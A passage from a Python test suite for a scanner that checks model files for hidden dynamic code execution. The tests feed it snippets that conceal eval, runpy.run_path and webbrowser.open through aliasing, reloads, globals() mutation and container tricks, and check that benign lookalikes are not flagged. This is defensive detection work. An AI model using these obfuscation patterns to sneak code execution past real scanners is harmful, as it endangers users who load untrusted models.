                b"for refresh in [print]:\n    pass\nrefresh(runpy)\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
                b"((refresh := print), refresh(runpy))\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy, sys, types\nrunpy.run_path = print\n"
                b"sys = types.SimpleNamespace(modules={})\nsys.modules.pop('runpy', None)\n"
                b"import runpy\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy, importlib, types\nrunpy.run_path = print\n"
                b"importlib = types.SimpleNamespace(reload=print)\n"
                b"importlib.reload(runpy)\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy, importlib\nrefresh = print\nrunpy.run_path = print\n"
                b"(False and (refresh := importlib.reload), refresh(runpy))\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy as rp, types\nrp.run_path = print\n"
                b"((rp := types.SimpleNamespace(run_path=print)), rp.run_path('safe'))\n"
            ),
            (b"import runpy as rp, types\n(rp := types.SimpleNamespace(run_path=print))\nrp.run_path('safe')\n"),
            (b"import runpy as rp, types\n[(rp := types.SimpleNamespace(run_path=print)), rp.run_path('safe')]\n"),
            (
                b"import runpy, sys, types\nrunpy.run_path = print\ns = sys\n"
                b"((s := types.SimpleNamespace(modules={})), s.modules.pop('runpy', None))\n"
                b"import runpy\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy, importlib\nrefresh = importlib.reload\nrunpy.run_path = print\n"
                b"list((refresh := print) for _ in [1])\nrefresh(runpy)\nrunpy.run_path('safe')\n"
            ),
        ],
    )
    def test_scan_model_preserves_safe_runpy_state_across_benign_replay_edges(self, source: bytes) -> None:
        assert "Dynamic module execution detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import webbrowser as wb\nfrom importlib import reload as refresh\nwb.open = print\n"
                b"(refresh := print)\nrefresh(wb)\nwb.open('safe')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nfrom importlib import reload as refresh\nwb.open = print\n"
                b"for refresh in [print]:\n    pass\nrefresh(wb)\nwb.open('safe')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nfrom importlib import reload as refresh\nwb.open = print\n"
                b"((refresh := print), refresh(wb))\nwb.open('safe')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb, importlib\nrefresh = importlib.reload\nwb.open = print\n"
                b"list((refresh := print) for _ in [1])\nrefresh(wb)\nwb.open('safe')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_preserves_safe_typed_state_after_reload_alias_rebinding(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern", "should_detect"),
        [
            (
                b"import runpy as old, sys\nold.run_path = print\ndel sys.modules['runpy']\n"
                b"import runpy as fresh\nold.run_path('safe')\n",
                "Dynamic module execution detected",
                False,
            ),
            (
                b"import runpy as old, sys\nold.run_path = print\ndel sys.modules['runpy']\n"
                b"import runpy as fresh\nfresh.run_path('payload.py')\n",
                "Dynamic module execution detected",
                True,
            ),
            (
                b"import webbrowser as old, sys\nold.open = print\ndel sys.modules['webbrowser']\n"
                b"import webbrowser as fresh\nold.open('safe')\n",
                "Web browser launch detected",
                False,
            ),
            (
                b"import webbrowser as old, sys\nold.open = print\ndel sys.modules['webbrowser']\n"
                b"import webbrowser as fresh\nfresh.open('https://example.invalid')\n",
                "Web browser launch detected",
                True,
            ),
            (
                b"import runpy as old, sys\nold.run_path = print\nclass Payload:\n"
                b"    del sys.modules['runpy']\n    import runpy as fresh\n    old.run_path('safe')\n",
                "Dynamic module execution detected",
                False,
            ),
        ],
    )
    def test_scan_model_tracks_module_generations_after_cache_eviction(
        self,
        source: bytes,
        expected_pattern: str,
        should_detect: bool,
    ) -> None:
        assert (expected_pattern in _execution_patterns(source, "payload.py")) is should_detect

    def test_typed_safe_overwrite_rejects_cross_dependent_tuple_swap(self) -> None:
        source = (
            "import webbrowser as wb\nmapping = wb.__dict__\nalias = {}\n"
            "alias, mapping = mapping, alias\nmapping.update(open=print)\n"
        )

        assert jit_script_module._compact_snippet_typed_print_overwrite_replay(source)[0] == set()

    @pytest.mark.parametrize(
        "unrelated_delete",
        [
            b"del other.run_path\n",
            b"other.__dict__.pop('run_path')\n",
            b"dict.pop(other.__dict__, 'run_path')\n",
        ],
    )
    def test_scan_model_keeps_runpy_call_after_unrelated_delete_before_setdefault(
        self,
        unrelated_delete: bytes,
    ) -> None:
        data = (
            b"import runpy as rp\nclass Other:\n    pass\n"
            b"other = Other()\nother.run_path = print\n"
            + unrelated_delete
            + b"rp.__dict__.setdefault('run_path', print)\nrp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "module_print_mutation",
        [
            b"globals()['print'] = eval\n",
            b"globals().__setitem__('print', eval)\n",
            b"globals().setdefault('print', eval)\n",
            b"globals().update(**{'print': eval})\n",
            b"dict.__setitem__(globals(), 'print', eval)\n",
            b"locals().__setitem__('print', eval)\n",
            b"namespace = globals()\nnamespace['print'] = eval\n",
            b"put = globals().__setitem__\nput('print', eval)\n",
            b"update = globals().update\nupdate(print=eval)\n",
            b"v = vars\nv(__builtins__).update(print=eval)\n",
            b"if enabled:\n    globals()['print'] = eval\n",
            b"__builtins__.print = eval\n",
            b"__builtins__['print'] = eval\n",
        ],
    )
    def test_scan_model_keeps_runpy_call_after_module_print_mutation(self, module_print_mutation: bytes) -> None:
        data = b"import runpy as rp\n" + module_print_mutation + b"rp.run_path = print\nrp.run_path('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "module_print_mutation",
        [
            b"if False:\n    globals()['print'] = eval\n",
            b"globals = lambda: {}\nglobals()['print'] = eval\n",
            b"v = vars\nv = lambda _value: {}\nv(__builtins__).update(print=eval)\n",
            b"dict = lambda *args: None\ndict.__setitem__(globals(), 'print', eval)\n",
        ],
    )
    def test_scan_model_keeps_safe_runpy_overwrite_when_module_print_mutation_is_inactive(
        self,
        module_print_mutation: bytes,
    ) -> None:
        data = b"import runpy as rp\n" + module_print_mutation + b"rp.run_path = print\nrp.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = [eval]\n"
                b"    callbacks[0] = len\n"
                b"    return callbacks[0](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = {'safe': len, 'unused': eval}\n"
                b"    return callbacks['safe'](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = {'run': eval}\n"
                b"    callbacks['run'] = len\n"
                b"    return callbacks.get('run')(value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = [[eval]]\n"
                b"    callbacks[0][0] = len\n"
                b"    return callbacks[0][0](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = [eval]\n"
                b"    callbacks[0] = len\n"
                b"    return callbacks[-1](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = [eval]\n"
                b"    callbacks[-1] = len\n"
                b"    return callbacks[0](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    callbacks = [eval]\n"
                b"    alias = callbacks\n"
                b"    alias[0] = len\n"
                b"    return callbacks[0](value)\n"
            ),
            (
                b"\x00\xffdef benign(value, flag):\n"
                b"    callbacks = [eval] if flag else {0: eval}\n"
                b"    callbacks[0] = len\n"
                b"    return callbacks[0](value)\n"
            ),
            (
                b"\x00\xffdef benign(value):\n"
                b"    object = helper\n"
                b"    return object.__getattribute__(__builtins__, 'eval')(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder):\n"
                b"    holder.sink = eval\n"
                b"    holder.sink = len\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder):\n"
                b"    holder.sink = eval\n"
                b"    holder = replacement\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder):\n"
                b"    setattr(holder, 'sink', eval)\n"
                b"    setattr(holder, 'sink', len)\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder):\n"
                b"    setattr(holder, 'sink', eval)\n"
                b"    holder = replacement\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder):\n"
                b"    object.__setattr__(holder, 'sink', eval)\n"
                b"    object.__setattr__(holder, 'sink', len)\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder, setattr):\n"
                b"    setattr(holder, 'sink', eval)\n"
                b"    return holder.sink(value)\n"
            ),
            (
                b"\x00\xffdef benign(value, holder, object):\n"
                b"    object.__setattr__(holder, 'sink', eval)\n"
                b"    return holder.sink(value)\n"
            ),
            (b"\x00\xffcallbacks = [eval]\ndef benign(value, callbacks):\n    return callbacks[0](value)\n"),
            (b"\x00\xffdef benign(value, callbacks=[eval]):\n    callbacks[0] = len\n    return callbacks[0](value)\n"),
        ],
    )
    def test_scan_model_avoids_stale_indirect_builtin_aliases(self, data: bytes) -> None:
        _assert_no_dangerous_builtin(data)

    @pytest.mark.parametrize(
        "data",
        [
            (b"\x00\xffdef payload(value, callbacks=[eval]):\n    return callbacks[0](value)\n"),
            (b"\x00\xffdef payload(value, *, callbacks={'run': eval}):\n    return callbacks['run'](value)\n"),
        ],
    )
    def test_scan_model_detects_dangerous_builtins_in_default_containers(self, data: bytes) -> None:
        _assert_eval_builtin_detected(data)

    @pytest.mark.parametrize("unsafe", [False, True])
    @pytest.mark.parametrize(
        "call",
        [
            "reduce(run, [p, p.reverse()])",
            "reduce(run, tuple([p, p.reverse()]))",
            "reduce(run, [p.reverse()], p)",
            "list(map(run, [p], [p.reverse()]))",
            "list(filter(run, [p, p.reverse() or [len]]))",
            "reduce(run, [p, (p.reverse(), (p := [len]), (run := len))])",
        ],
    )
    def test_invoker_arguments_mutate_before_callback_replay(self, call: str, unsafe: bool) -> None:
        program = (
            "from functools import reduce\n"
            "def run(x, y=None): x.reverse(); x[0]('0')\n"
            f"p = [{'eval, len' if unsafe else 'len, eval'}]\n"
            f"{call}"
        )
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(program))
        assert visitor.findings == ({"eval"} if unsafe else set())
        assert not visitor.limits

    @pytest.mark.parametrize("unsafe", [False, True])
    @pytest.mark.parametrize(
        ("iterable", "sink"),
        [
            ("tuple([cb, (cb := other)])", "x"),
            ("list(iter((cb, (cb := other))))", "x"),
            ("{cb: (cb := other), 1: 2}", "x"),
            ("enumerate([cb, (cb := other)])", "x[1]"),
            ("zip([cb, None], [(cb := other), None])", "x[0]"),
            ("tuple(enumerate(zip([cb, (cb := other)])))", "x[1][0]"),
        ],
    )
    def test_invoker_captures_wrapped_iterable_slots(self, iterable: str, sink: str, unsafe: bool) -> None:
        program = (
            "from functools import reduce\n"
            f"def run(x, y): {sink}('0')\n"
            f"cb, other = {'eval, len' if unsafe else 'len, eval'}\n"
            f"reduce(run, {iterable})"
        )
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(program))
        assert visitor.findings == ({"eval"} if unsafe else set())
        assert not visitor.limits

    @pytest.mark.parametrize(
        "body",
        [
            "return list(map(eval, values))",
            "return list(filter(eval, values))",
            "return sorted(values, key=eval)",
            "return min(values, key=eval)",
            "return max(values, key=eval)",
            "import functools\n    return functools.partial(eval, values[0])()",
            "import functools as ft\n    return ft.partial(eval, values[0])()",
            "from functools import partial as bind\n    runner = bind(eval, values[0])\n    return runner()",
        ],
    )
    def test_scan_model_detects_dangerous_builtins_used_as_callbacks(self, body: str) -> None:
        detector = JITScriptDetector()
        data = f"\x00\xffdef payload(values):\n    {body}\n".encode()

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    @pytest.mark.parametrize(
        "data",
        [
            (b"\x00\xffdef benign(values, map):\n    return list(map(eval, values))\n"),
            (b"\x00\xffdef benign(values, sorted):\n    return sorted(values, key=eval)\n"),
            (b"\x00\xffdef benign(value, functools):\n    return functools.partial(eval, value)()\n"),
            (
                b"\x00\xffdef benign(value):\n"
                b"    from functools import partial\n"
                b"    partial = helper\n"
                b"    return partial(eval, value)()\n"
            ),
            (b"\x00\xffdef benign(value):\n    import functools\n    return functools.partial(eval, value)\n"),
            (b"\x00\xffdef benign(value):\n    return helper(eval, value)\n"),
        ],
    )
    def test_scan_model_avoids_noninvoking_or_shadowed_callback_lookalikes(self, data: bytes) -> None:
        _assert_no_dangerous_builtin(data)

    @pytest.mark.parametrize(
        "body",
        [
            "callbacks = [eval]\n    (sink,) = callbacks\n    return sink(value)",
            "callbacks = [[eval]]\n    ((sink,),) = callbacks\n    return sink(value)",
            "callbacks = [eval]\n    for sink in callbacks:\n        return sink(value)",
            "callbacks = [(eval, 1)]\n    for sink, _ in callbacks:\n        return sink(value)",
        ],
    )
    def test_scan_model_resolves_dangerous_builtins_from_tracked_sequence_state(self, body: str) -> None:
        _assert_eval_body_detected(body)

    @pytest.mark.parametrize(
        "body",
        [
            "callbacks = [eval]\n    callbacks[0] = len\n    (sink,) = callbacks\n    return sink(value)",
            "callbacks = [eval]\n    callbacks[0] = len\n    for sink in callbacks:\n        return sink(value)",
            "callbacks = {0: eval}\n    (sink,) = callbacks\n    return sink(value)",
            "callbacks = {'run': eval}\n    for sink in callbacks:\n        return sink(value)",
        ],
    )
    def test_scan_model_avoids_stale_tracked_sequence_state(self, body: str) -> None:
        _assert_benign_body_no_builtin(body)

    @pytest.mark.parametrize(
        "setup",
        [
            "p = [eval, len]\nq = p.copy() if flag else p.copy()",
            "def make():\n    p = [eval, len]\n    return p.copy()\nq = make()",
            "def make(): return [eval, len].copy()\nq = make()",
            "p = [eval, len]\nq = p.copy().copy()",
            "def make(): return [eval, len]\nq = make().copy()",
            "def clone(p): return p.copy()\nq = clone([eval, len])",
        ],
    )
    def test_inline_list_copy_retains_mutable_callback_slots(self, setup: str) -> None:
        for callback, expected in (("eval", {"eval"}), ("len", set())):
            source = f"{setup}\nq.append({callback}); q = [] + q; q.append(len); q[-2]('0')"
            assert _analyze_aliases(source) == (expected, set())

    @pytest.mark.parametrize("entries, expected", [("eval, len", {"eval"}), ("len, eval", set())])
    def test_list_copy_argument_freezes_outer_slots(self, entries: str, expected: set[str]) -> None:
        source = f"def select(p, other): return p\np = [{entries}]\nq = select(p.copy(), p.reverse())\nq[0]('0')"
        assert _analyze_aliases(source) == (expected, set())

    @pytest.mark.parametrize("entries, expected", [("len, eval", {"eval"}), ("eval, len", set())])
    def test_shallow_list_copy_argument_shares_nested_slots(self, entries: str, expected: set[str]) -> None:
        source = (
            "def select(p, other): return p\ndef clone(p): return p.copy()\n"
            f"p = [{entries}]\nq = select(clone([p]), p.reverse())\nq[0][0]('0')"
        )
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source)) == expected

    @pytest.mark.parametrize(
        ("setup", "target", "dangerous_index"),
        [
            ("q = [list(p), p.reverse()][0]; q.reverse()", "q", 1),
            ("q = [p + [], p.reverse()]; q[0].reverse()", "q[0]", 1),
            ("q = {0: p * 1, 1: p.reverse()}; q[0].reverse()", "q[0]", 1),
            ("q = [p[:], p.reverse()][0]; q.reverse()", "q", 1),
            ("q = [(t := p[:]), t.reverse()][0]; q.reverse()", "q", 0),
            ("q = (p[::-1], p.pop()); q[0].reverse()", "q[0]", 0),
            ("q = {0: p[:], 1: p.reverse()}; q[0].reverse()", "q[0]", 1),
            ("q = [(t := p.copy()), t.reverse()]; p.reverse()", "q[0]", 1),
            ("q = [(t := p.copy()), t.reverse()]; q[0].reverse()", "q[0]", 0),
            ("def g(): p.reverse(); return p.copy()\nq = [g()]; q[0].reverse()", "q[0]", 0),
            ("def g(): p.reverse(); return p.copy()\nq = [g()]; p.reverse()", "q[0]", 1),
            ("def g(): p.reverse(); return p.copy()\nq = [g()]; p.reverse()", "p", 0),
            ("def g(): p.reverse(); return p.copy()", "p", 0),
        ],
    )
    def test_list_copy_side_effects_follow_evaluation_order(
        self, setup: str, target: str, dangerous_index: int
    ) -> None:
        for i in (0, 1):
            source = f"p = [eval, len]\n{setup}\n{target}[{i}]('0')"
            assert _analyze_aliases(source) == ({"eval"} if i == dangerous_index else set(), set())

    @pytest.mark.parametrize("entries, expected", [("len, eval", {"eval"}), ("eval, len", set())])
    def test_copy_of_projected_child_detaches_its_slots(self, entries: str, expected: set[str]) -> None:
        source = (
            f"rows = [[{entries}]]\nc = rows.copy()\nt = rows[0]\nt.reverse()\np = c[0].copy()\nt.reverse()\np[0]('0')"
        )
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source)) == expected

    @pytest.mark.parametrize("entries, expected", [("len, eval", {"eval"}), ("eval, len", set())])
    @pytest.mark.parametrize("wrapper", ["[p.copy()]", "(p.copy(),)", "{0: clone(p)}"])
    def test_copied_list_in_literal_keeps_its_identity(self, wrapper: str, entries: str, expected: set[str]) -> None:
        source = f"def clone(arg): return arg.copy()\np = [{entries}]\nq = {wrapper}\nq[0].reverse()\nq[0][0]('0')"
        assert _analyze_aliases(source) == (expected, set())

    @pytest.mark.parametrize(
        "definition",
        ["def saved(x=q): return x", "def saved(*, x=q): return x", "saved = lambda x=q: x"],
    )
    def test_rebinding_a_default_sequence_name_preserves_the_original_object(self, definition: str) -> None:
        prefix = f"q = [len, eval]\n{definition}\nq = [eval, len]\n"
        for call, expected in (("saved()", set()), ("saved(x=q)", {"eval"})):
            assert _analyze_aliases(prefix + f"p = {call}\np[0]('0')") == (expected, set())

    @pytest.mark.parametrize("entries, expected", [("len, eval", {"eval"}), ("eval, len", set())])
    def test_repeated_calls_return_the_same_mutable_default(self, entries: str, expected: set[str]) -> None:
        source = f"def saved(x=[{entries}]): return x\np = saved(); p.reverse()\nq = saved(); q[0]('0')"
        assert _analyze_aliases(source) == (expected, set())

    @pytest.mark.parametrize("first, second", [("len", "eval"), ("eval", "len")])
    def test_conflicting_factory_defaults_do_not_exchange_slots(self, first: str, second: str) -> None:
        prefix = (
            "def factory(x):\n    def saved(q=x): return q\n    return saved\n"
            f"a = factory([{first}]); b = factory([{second}])\n"
        )
        for expression, expected in (("a()", set()), ("b()", set()), ("a([eval])", {"eval"}), ("b(q=[len])", set())):
            assert _analyze_aliases(prefix + f"p = {expression}; p[0]('0')") == (
                expected,
                {"jit_sequence_work_limit"} if expression in ("a()", "b()") else set(),
            )

    def test_default_sequence_snapshots_share_the_work_budget(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        definitions = "\n".join(f"def saved{i}(x=[len, len, len, len]): pass" for i in range(12))
        visitor.visit(ast.parse(definitions + "\neval('0')"))
        assert sum(len(binding[2]) for binding, _ in visitor._captured_defaults.values()) <= 16
        assert visitor.limits == {"jit_sequence_work_limit"}
        assert visitor.findings == {"eval"}

    @pytest.mark.parametrize("index, expected", [(0, set()), (1, {"eval"})])
    def test_helper_returns_live_parameter_after_mutation(self, index: int, expected: set[str]) -> None:
        source = (
            "def cp(x): return x.copy()\ndef rev(x): x.reverse(); return x\n"
            f"r = [len, eval]; p = cp(r); q = rev(p); q.insert(0, len); p[{index}]('0')"
        )
        assert _analyze_aliases(source) == (expected, set())

    @pytest.mark.parametrize(
        "helper", ["def child(x): return x[0]", "def child(x): y = x; return y[-1]", "child = lambda x: x[0]"]
    )
    @pytest.mark.parametrize(
        "write",
        [
            "r = child(q); r.reverse()",
            "child(q).reverse()",
            "list.reverse(child(q))",
            "(child(q) if flag else q[0]).reverse()",
        ],
    )
    def test_returning_a_projected_list_preserves_the_live_child(self, helper: str, write: str) -> None:
        setup = f"{helper}\np = [eval, len]; q = [p.copy()]; {write}"
        for index, expected in ((0, set()), (1, {"eval"})):
            assert _analyze_aliases(f"{setup}\nq[0][{index}]('0')") == (expected, set())

    @pytest.mark.parametrize("write", ["f().append(p.pop(0))", "list.insert(f(), 0, p.pop())"])
    def test_helper_receiver_sees_mutations_during_argument_evaluation(self, write: str) -> None:
        for slots, expected in (("len, eval", {"eval"}), ("eval, len", set())):
            source = f"p = [{slots}]\ndef f(): return p\n{write}; p[0]('0')"
            assert _analyze_aliases(source) == (expected, set())

    def test_returned_mapping_update_follows_argument_effects(self) -> None:
        for callback in ("eval", "len"):
            source = (
                "p = {'run': eval}; q = [p]\ndef get(): return p\n"
                f"def reset(): p.clear(); return {callback}\nget().update(run=reset()); q[0]['run']('0')"
            )
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    def test_returned_mapping_update_warns_about_an_unknown_receiver(self) -> None:
        limits: set[str] = set()
        tree = ast.parse("p = {}; q = {}\ndef get(): return p if flag else q\nget().update(run=eval)")
        JITScriptDetector._dangerous_builtin_calls_in_tree(tree, limits=limits)
        assert "jit_sequence_work_limit" in limits

    @pytest.mark.parametrize("iterable", ["range(1)", "range(2)", "[0, 1]"])
    def test_copied_comprehension_children_have_independent_mutable_slots(self, iterable: str) -> None:
        source = f"p = [eval, len]; q = [p.copy() for _ in {iterable}]; q[0].reverse()"
        for target, expected in (("q[0][0]", set()), ("q[0][1]", {"eval"}), ("p[0]", {"eval"})):
            assert _analyze_aliases(f"{source}\n{target}('0')") == (expected, set())
        if iterable != "range(1)":
            tree = ast.parse(f"{source}\nq[-1][0]('0')")
            assert JITScriptDetector._dangerous_builtin_calls_in_tree(tree) == {"eval"}

    @pytest.mark.parametrize("entries", ["eval, len", "len, eval"])
    @pytest.mark.parametrize(
        "create", ["g=(p.copy() for _ in range(1))", "def make(): return (x.copy() for x in (p,p))\ng=make()"]
    )
    def test_deferred_generator_copies_do_not_publish_stale_callbacks(self, entries: str, create: str) -> None:
        source = f"p=[{entries}]\n{create}\np.reverse(); q=list(g); q[0][0]('0')"
        assert _analyze_aliases(source) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("constructor", ["list", "tuple"])
    def test_immediately_materialized_generator_copies_keep_their_slots(self, constructor: str) -> None:
        source = f"p=[eval,len]; q={constructor}(p.copy() for _ in range(1)); p.reverse()"
        for index, expected in ((0, {"eval"}), (1, set())):
            assert _analyze_aliases(f"{source}; q[0][{index}]('0')") == (expected, set())

    def test_large_copy_comprehension_keeps_bounded_child_identities(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 16)
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse("p = [eval, len]; q = [p.copy() for _ in range(1000000000)]"))
        assert len(visitor._child_ids(visitor._lookup_container_identity("q"))) <= 32
        assert visitor.limits == {"jit_sequence_work_limit"}

    def test_multiple_live_parameter_returns_report_uncertain_identity(self) -> None:
        source = "def f(x, y):\n    if flag: return x\n    return y\np = f([len], [eval]); p[0]('0')"
        assert _analyze_aliases(source)[1] == {"jit_sequence_work_limit"}

    def test_returning_list_copies_charges_retained_slots(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        source = "def make(): p = [len, len, len, len]; return p.copy()\n"
        source += "\n".join(f"q{i} = make()" for i in range(32))
        visitor.visit(ast.parse(source))
        retained = {
            id(slots): len(slots) for name, slots in visitor.state[0].containers.items() if name.startswith("q")
        }
        assert sum(retained.values()) <= 32 + 4  # Plus one shared definition snapshot.
        assert visitor.limits == {"jit_sequence_work_limit"}

    @pytest.mark.parametrize(
        "short, long, index",
        [
            ("[]", "[len]", -1),
            ("[len]", "[len, len]", -2),
            ("list(range(0))", "[len]", -1),
            ("list('')", "list(range(1, 0, -1))", -1),
        ],
    )
    @pytest.mark.parametrize("statement", [True, False])
    def test_conditional_sequence_lengths_survive_mutation(
        self, short: str, long: str, index: int, statement: bool
    ) -> None:
        setup = (
            f"if value:\n        q = {long}\n    else:\n        q = {short}"
            if statement
            else f"q = {short} if value else {long}"
        )
        body = setup + "\n    q = q + [eval, len]; q.reverse()\n    "
        _assert_eval_body_detected(body + f"return q[{index}](value)")
        _assert_benign_body_no_builtin(body + "return q[0](value)")

    @pytest.mark.parametrize(
        "setup",
        [
            "if flag: q = list(values)\nelse: q = [len]",
            "values = list(values)\nq = [len] if flag else values",
            "q = list(range(n)) if flag else [len]",
            "range = unknown\nq = [len] if flag else list(range(0))",
            "if flag: p = []; q = [len]\nelse: p = [len]; q = list(values)",
        ],
    )
    def test_unknown_sequence_choice_preserves_known_offsets_and_reports_limit(self, setup: str) -> None:
        for index, expected in ((1, {"eval"}), (0, set())):
            source = f"{setup}\nq = q + [eval, len]; q.reverse(); q[{index}]('0')"
            assert _analyze_aliases(source) == (expected, {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "setup",
        [
            "q = [eval, len] if flag else [eval, len]",
            "if flag: q = [eval, len]\nelse: q = [eval, len]",
            "p = [eval, len]\nq = p if flag else p",
            "p = [eval, len]\nb = p.copy()\nif flag: q = p\nelse: q = b",
        ],
    )
    def test_equal_length_choices_keep_the_selected_mutable_identity(self, setup: str) -> None:
        for callback in ("eval", "len"):
            source = f"{setup}\nq.append({callback}); q = [] + q; q.append(len); q[-2](payload)"
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    @pytest.mark.parametrize("callback", ["len", "eval"])
    def test_equal_length_choices_replay_with_receiver_aliases(self, callback: str) -> None:
        source = (
            "class Model:\n"
            f"    def setup(self): self.run = {callback}\n"
            "    def call(self, flag):\n"
            "        q = [len, len] if flag else [len, self.run]\n"
            "        q.append(len); q = [] + q; q.append(len); q[-3](payload)"
        )
        assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    @pytest.mark.parametrize(
        "setup",
        [
            "def make(): return [eval, len]\nq = make()",
            "def make(): p = [eval, len]; return p\nq = make()",
            "make = lambda: [eval, len]\nempty = []; q = make(); q += empty",
            "def inner(): return [eval, len]\ndef make(): return inner()\nq = make()",
            "p = [len, eval]\ndef make(): return p\np.reverse(); q = make()",
        ],
    )
    def test_helper_sequence_return_preserves_list_writes(self, setup: str) -> None:
        for callback in ("eval", "len"):
            source = f"{setup}\nr = q; q.append({callback}); q = [] + r; q.append(len); q[-2](payload)"
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    @pytest.mark.parametrize("body", ["return {slots}", "p = {slots}; return p"])
    def test_helper_sequence_returns_share_the_retention_budget(
        self, monkeypatch: pytest.MonkeyPatch, body: str
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        source = "def make(): " + body.format(slots="[" + "len," * 24 + "]") + "\n"
        source += "\n".join(f"q{i} = make()" for i in range(12))
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(source))
        assert visitor.limits == {"jit_sequence_work_limit"}
        # One fresh snapshot plus the original summary fits the allowance.
        assert len({id(visitor._lookup_container_alias(f"q{i}")) for i in range(12)}) <= 2

    @pytest.mark.parametrize(("value", "name"), [("p", "p"), ("p[:]", "q"), ("[p[0], p[1]]", "q")])
    def test_helper_return_reuses_current_alias_slots(self, value: str, name: str) -> None:
        source = f"p = [eval, len]\ndef make(): return {value}\np.reverse(); q = make(); q.append(len)"
        for index in (0, 1):
            tree = ast.parse(f"{source}\n{name}[{index}]('0')")
            assert JITScriptDetector._dangerous_builtin_calls_in_tree(tree) == ({"eval"} if index else set())

    @pytest.mark.parametrize("index", [0, 1])
    def test_inline_callback_uses_the_copy_returned_at_call_time(self, index: int) -> None:
        source = f"p = [eval, len]\ndef make(): return p.copy()\np.reverse(); make()[{index}]('0')"
        assert _analyze_aliases(source) == ({"eval"} if index else set(), set())

    @pytest.mark.parametrize("copy", ["p.copy()", "clone(p)", "clone(p).copy()", "list(clone(p))", "tuple(p)"])
    def test_inline_shallow_copies_read_current_child_slots(self, copy: str) -> None:
        source = "def clone(x): return x.copy()\np = [[eval, len]]; p[0].reverse(); "
        for index in (0, 1):
            assert _analyze_aliases(f"{source}{copy}[0][{index}]('0')") == ({"eval"} if index else set(), set())

    @pytest.mark.parametrize(
        "setup",
        [
            "q = [[eval, len]][0]",
            "p = [[eval, len]]; q = p[0]",
            "p = [[eval, len]]; q = p[-1]",
            "p = [{'x': [eval, len]}]; q = p[0]['x']",
            "p = [{0: [eval, len]}]; q = p[0][0]",
            "class A: pass\na = A(); a.p = [eval, len]; q = a.p",
            "def make(): return [[eval, len]]\nq = make()[0]",
            "def make(): return [[eval, len]][0]\nq = make()",
            "p = [eval, len]; q = [p][0]",
            "p = [eval, len]; r = [p]; q = r[0]",
            "p = ([eval, len],); q, = p",
        ],
    )
    @pytest.mark.parametrize(
        "write", ["t.append({cb}); q = [] + q; q.append(len); q[-2]", "t *= 2; q += [eval]; t[{i}]"]
    )
    def test_projected_sequence_aliases_share_writes(self, setup: str, write: str) -> None:
        for callback, index in (("len", -2), ("eval", -1)):
            source = f"{setup}\nt = q; {write.format(cb=callback, i=index)}('0')"
